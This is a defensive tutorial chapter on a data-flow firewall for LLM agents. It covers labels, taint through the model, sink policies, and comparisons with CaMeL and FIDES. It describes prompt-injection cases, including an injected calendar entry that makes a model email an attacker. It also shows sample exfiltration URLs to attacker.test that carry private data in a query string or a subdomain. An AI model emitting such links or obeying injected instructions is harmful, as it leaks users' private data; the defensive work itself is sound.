# 11. The data-flow firewall

> **Planned work.** This chapter describes Phase 2 of the [roadmap](../ROADMAP.md).
> None of it is in the code yet. When it lands, this chapter will point at the code.

## Why it matters here

Chapter 10 ended with a choice: guess what attacks say, or control where data can
go. This chapter is the second option, the idea SentinelCore is built around. Think
of a network firewall, but instead of asking "which port is this packet for?", it
asks "where did this data come from, how sensitive is it, and where is it going?"

## The idea

### Labels

Every piece of content that passes through the gateway gets a **label** with two parts:

| Part | Question | Values (simplest form) | Raised by |
|---|---|---|---|
| **Integrity** | Can we trust it? | trusted, untrusted | Text from web pages, emails, tool results, unknown tools |
| **Confidentiality** | Who may see it? | public, private, or a set of allowed readers | PII, secrets, other people's data |

The user's own prompt is trusted. A web page is untrusted. An email is untrusted
and private.

### Combining labels

When content is built from several inputs, its label is the **join** of theirs:

- **Integrity goes down.** Trusted + untrusted = untrusted. One drop of attacker
  text taints the result.
- **Confidentiality goes up.** Public + private = private. If the readers are sets,
  the result may be read only by those allowed to read **every** input (the
  intersection).

Labels that combine this way form a **lattice**, the structure behind decades of
**information flow control** (IFC) research. The rule of thumb: labels only move in
the safe direction unless someone with authority says otherwise.

### Taint through a model

A normal program can track exactly which input produced which output. A model
cannot: its output depends on everything in its context. So the safe assumption is:

> **The model's output carries the join of the labels of everything in its context.**

If the context holds one untrusted email, every tool call the model makes after
that is "influenced by untrusted content". That is coarse, and it is safe.

### Sinks and actions

A **sink** is anywhere data leaves: the exit channels of chapter 10. At each sink the
gateway compares the data's label with a policy and picks an action:

| Action | Meaning | Example |
|---|---|---|
| **Allow** | Pass unchanged | A trusted reply to an address the user typed |
| **Mask** | Replace sensitive parts | Phone numbers masked before an email to an outside address |
| **Strip** | Remove the risky part | Query strings removed from URLs in an answer |
| **Ask** | Hold it and ask the user | An untrusted-influenced `send_email` to a new address |

Integrity rules stop **actions**, confidentiality rules stop **leaks**. For example:
"an untrusted-influenced call to `delete_file` needs the user's approval", and
"private data may not go to an address outside the user's contacts".

A policy might read like this (a sketch; the real format is designed in Phase 2):

```yaml
sinks:
  tool:send_email:
    - when: {arg: to, not_in: user.contacts}
      and: {influenced_by: untrusted}
      do: ask
    - when: {arg: body, contains: pii}
      and: {arg: to, outside_domain: example.com}
      do: mask
  answer:urls:
    - when: {influenced_by: untrusted}
      do: strip_query
```

### How the research does it

Two research systems apply these ideas to agents. Both are open source; what follows
comes from their code.

**CaMeL** (Google DeepMind and ETH Zurich). The agent is split in two:

- A **privileged model** sees only the user's request and writes a small program
  for the task. It never sees untrusted data, so it cannot be injected.
- A **quarantined model** reads untrusted data and can only fill in a fixed
  structure (a Pydantic schema). It has no tools. If the data does not contain the
  answer, it raises an error instead of improvising.
- A custom **Python interpreter** runs the program and tracks, for every value, its
  **sources** and its allowed **readers**.
- **Security policies** run before each tool call. The `send_email` policy allows
  the call if the recipients came from the user; otherwise the recipients must be
  among the allowed readers of the body, subject and attachments.

The authors describe it as a research artifact that may contain bugs.

**FIDES** (Microsoft). A planner model works in a loop, and every tool result is
labelled from a **confidentiality lattice** ({Low, High}, or sets of readers) and an
**integrity lattice** ({Trusted, Untrusted}), combined as a product. Labels are
attached to fields of the tool's Pydantic schema and joined as data flows. With
**variable passing**, untrusted results are stored in variables the planner refers
to by name without reading them, so their text cannot steer it. Policies are checked
at tool calls.

### Where SentinelCore differs

CaMeL and FIDES change how the agent works: a new planner, a new interpreter. That
gives precise tracking, but you must rebuild your agent around them.

SentinelCore is a **gateway**: the agent keeps its code and only points its model
API address at SentinelCore. The gateway sees the messages, tool definitions, tool
calls and tool results go by, labels them, and enforces policy at the sinks. The
trade-off is precision. Because it cannot see inside the model, it uses the
coarse rule above, which may block or ask more often than a precise system would.
Phase 2 measures that cost on AgentDojo: no defence, blocking everything, and data-flow
control, comparing attacks stopped against tasks completed.

### Limits to be honest about

- **Masking can be dodged** if the model rewrites the data: digits spelled out,
  translated, base64-encoded. Labels on the **context** still apply, so the call is
  still flagged as influenced; only the masking is fooled.
- **Covert channels**: an injected model can leak a bit at a time through which of
  two allowed actions it picks.
- **Asking too often trains people to click yes.** "Ask" must be rare to be useful.
- **Labels are only as good as their sources.** A tool wrongly marked trusted is a
  hole.

## In the code

Phase 2 is being built in steps. Step 1, the labels, is in
`backend/flow/labels.py`:

```python
label_messages(messages, trusted_tools=(), private_tools=())  # one Label per message
context_label(messages, ...)                                   # the label of the model's next output
join(*labels)                                                  # lowest integrity, highest confidentiality
```

- `system`, `developer` and `user` messages are **trusted**. A `tool` result is
  **untrusted** unless its tool is in `trusted_tools`. The tool's name comes from
  the assistant's call with the same `tool_call_id`, so a result cannot claim to
  be from a trusted tool.
- A message is **private** if the PII detector (chapter 7) finds personal data in
  it, or if its tool is in `private_tools`.
- An `assistant` message carries the join of everything before it: the model
  read it all, and the gateway cannot see which part it used.

The gateway already records `context_label` in each `chat_completion` audit entry,
for example `{"integrity": "untrusted", "confidentiality": "private", "sources":
["tool:search_calendar_events", "system", "user"]}`. That is the label of the tool
calls the model made in that turn. `tests/test_flow_labels.py` labels a request
recorded from the chapter 14 pilot, where the model emailed the attacker after
reading an injected calendar entry: the label says that call was untrusted-influenced.

Step 2, **argument provenance**, is in `backend/flow/provenance.py`. The context
label alone would block every action after any tool result; provenance asks, for
each argument of a tool call, which messages contain its value:

```python
trace_tool_call(messages, "send_email", {"recipients": ["mark@example.com"], ...})
# -> [ArgumentOrigin(path="recipients[0]", integrity="trusted", sources={"user"}), ...]
```

| The value appears in | Its integrity | Example |
|---|---|---|
| a user, system or trusted-tool message | trusted | an address the user typed |
| only untrusted tool results | untrusted | the attacker's address from an injected email |
| no source at all | unknown | an email body the model wrote |

The model's own earlier messages are not sources: otherwise it could repeat an
attacker's value and launder it. Matching ignores case and spacing and needs whole
tokens, so `13` is not found inside `2013`. On the chapter 14 pilot, every
argument of the attacker's `send_email` (recipient, subject, body) traces to the
injected calendar entry.

Step 3, the **egress policy file**, is `backend/flow/egress.py`. It's validated
as strictly as the policy rules of chapter 7, because a typo must never silently
allow an action:

```yaml
version: 1
default: {untrusted: ask}                 # any tool not listed
tools:
  read_only: [search_emails, get_file_by_id]
  trusted_results: [get_current_day, search_contacts_by_name]
  private_results: [get_balance]
sinks:
  send_email: {key_args: [recipients, cc, bcc], untrusted: block}
  create_file: {untrusted: allow}
```

The rule for a sink: if the context is untrusted-influenced and a **key argument**
did not come from a trusted source, apply `untrusted`. The product ships
`backend/flow/egress.yaml`, which knows no tools and so asks about every action
after untrusted content. `bench/agentdojo-egress.yaml` classifies all 69 AgentDojo
tools, and a test checks that every key argument is a real parameter: a misspelt
`recipient` for `recipients` would match nothing and so protect nothing.

Its one deliberate weakness: the travel catalogues and the address book count as
trusted, so an injection that names a real hotel or a real contact passes the
check for that argument. Treating them as untrusted would block most travel tasks.

Step 4, **enforcement**, is `backend/flow/enforce.py` plus the gateway. For every
tool call in the model's reply, `decide()` returns allow, block or ask:

| Case | Decision |
|---|---|
| a read-only tool, or a conversation that read nothing untrusted | allow |
| a key argument not traced to a trusted source (untrusted, or found nowhere) | the policy's action |
| a sink without key arguments, or a tool not in the policy, after untrusted content | the policy's action |
| every key argument traced to the user or a trusted tool | allow |

With `EGRESS_MODE=enforce`, the gateway removes a refused call from the reply, so the
agent has nothing to run. If that leaves the reply with no calls, it sends the
conversation back to the model once more (at most twice), with a note naming the
refused call and asking it to carry on with the user's request. Without that, a
blocked attack would also end the user's task. "Ask" is treated as a refusal,
because the gateway has no screen to ask on.

The default is `EGRESS_MODE=monitor`: every decision is recorded and nothing is
blocked, because the shipped policy knows no tools and enforcing it would refuse
every action after any tool result. Each `chat_completion` audit entry records the
mode, the decisions (tool, action, reason, and the argument paths and sources that
caused them, never the values) and the number of retries. That record is what
Phase 4 sends to a SIEM.

Step 5, the **answer sink**, is `backend/flow/answers.py`. An injected instruction
can make the model write private data into a link or an image in its answer:
`![chart](https://attacker.test/p.png?d=<balance>)`. The user's app renders it,
fetches the image, and the data reaches the attacker without any tool call. So when
the conversation has read untrusted content, the gateway removes the query string
and `#fragment` of every URL in the answer and keeps the host and path, so ordinary
links still work. The audit entry lists the hosts (`answer_urls_stripped`), never
the removed values. The policy's `answer: {urls: strip_query}` turns it on (the
default), and `{urls: allow}` off.

Its limit: data hidden in the path or a subdomain (`https://<secret>.attacker.test/`)
still gets through. Allowing only known hosts would close that, at the cost of most
links.

Still to come: measuring all of this on AgentDojo (chapter 14).

## Try it

Label Priya's story from chapter 1 by hand.

| Step | Content | Integrity | Confidentiality |
|---|---|---|---|
| 1 | Priya: "Summarise my unread email" | trusted | private (Priya) |
| 2 | Tool result: the attacker's email | ? | ? |
| 3 | Tool result: the bank statement email | ? | ? |
| 4 | Model output: `send_email(to="attacker@...", body=...)` | ? | ? |

Fill in the blanks using the join rules, then decide the action at the sink. Which
rule stops the leak? Would it still stop it if the email asked for a summary to be
posted to a URL instead?

## Build it yourself

Add labels to your toy agent from chapter 9. Tests first:

```python
def test_injected_forward_is_blocked():
    run("Summarise my inbox")
    assert SENT == []

def test_user_requested_send_is_allowed():
    run("Email ana@yourcompany.test that I am late")
    assert SENT and SENT[0][0] == "ana@yourcompany.test"

def test_blocked_attempts_are_logged():
    run("Summarise my inbox")
    assert any(e["action"] == "block" for e in AUDIT)
```

Steps:

1. Make a `Labeled` value: `text`, `trusted: bool`, `readers: set[str] | None`
   (`None` = public), and a `join` function.
2. Label every tool result: `read_inbox` returns untrusted, private.
3. Give the context a running label: the join of everything added to it.
4. At `send_email`: allow if the recipient appears in the **trusted** part of the
   context (the user's own words); otherwise allow only if the recipient may read
   the body. Else block and write an audit entry.
5. Check all three tests pass and the chapter 9 attack test now fails. Update it
   to assert the attack is blocked.

## Check yourself

1. Why does integrity go down and confidentiality go up when labels are joined?
2. Why must the gateway give the model's output the join of its whole context?
3. What does CaMeL's privileged model never see, and why does that matter?
4. What does SentinelCore give up by being a gateway instead of a new agent design,
   and what does it gain?
5. Name a leak that a label-based firewall does not stop.

## Go deeper

- [CaMeL source code](https://github.com/google-research/camel-prompt-injection)
- [FIDES source code and tutorial](https://github.com/microsoft/fides)
- [Simon Willison: the Dual LLM pattern (2023)](https://simonwillison.net/2023/Apr/25/dual-llm-pattern/),
  the idea CaMeL makes rigorous
- [Sabelfeld and Myers, "Language-based information-flow security" (2003)](https://www.cs.cornell.edu/andru/papers/jsac/sm-jsac03.pdf),
  the classic survey of IFC
- [RELATED_WORK.md](../RELATED_WORK.md): how SentinelCore compares with CaMeL,
  FIDES, AgentDojo and MCPTox, with every number checked against the papers

Next: [12. Testing and engineering practice](12-testing-and-engineering.md)
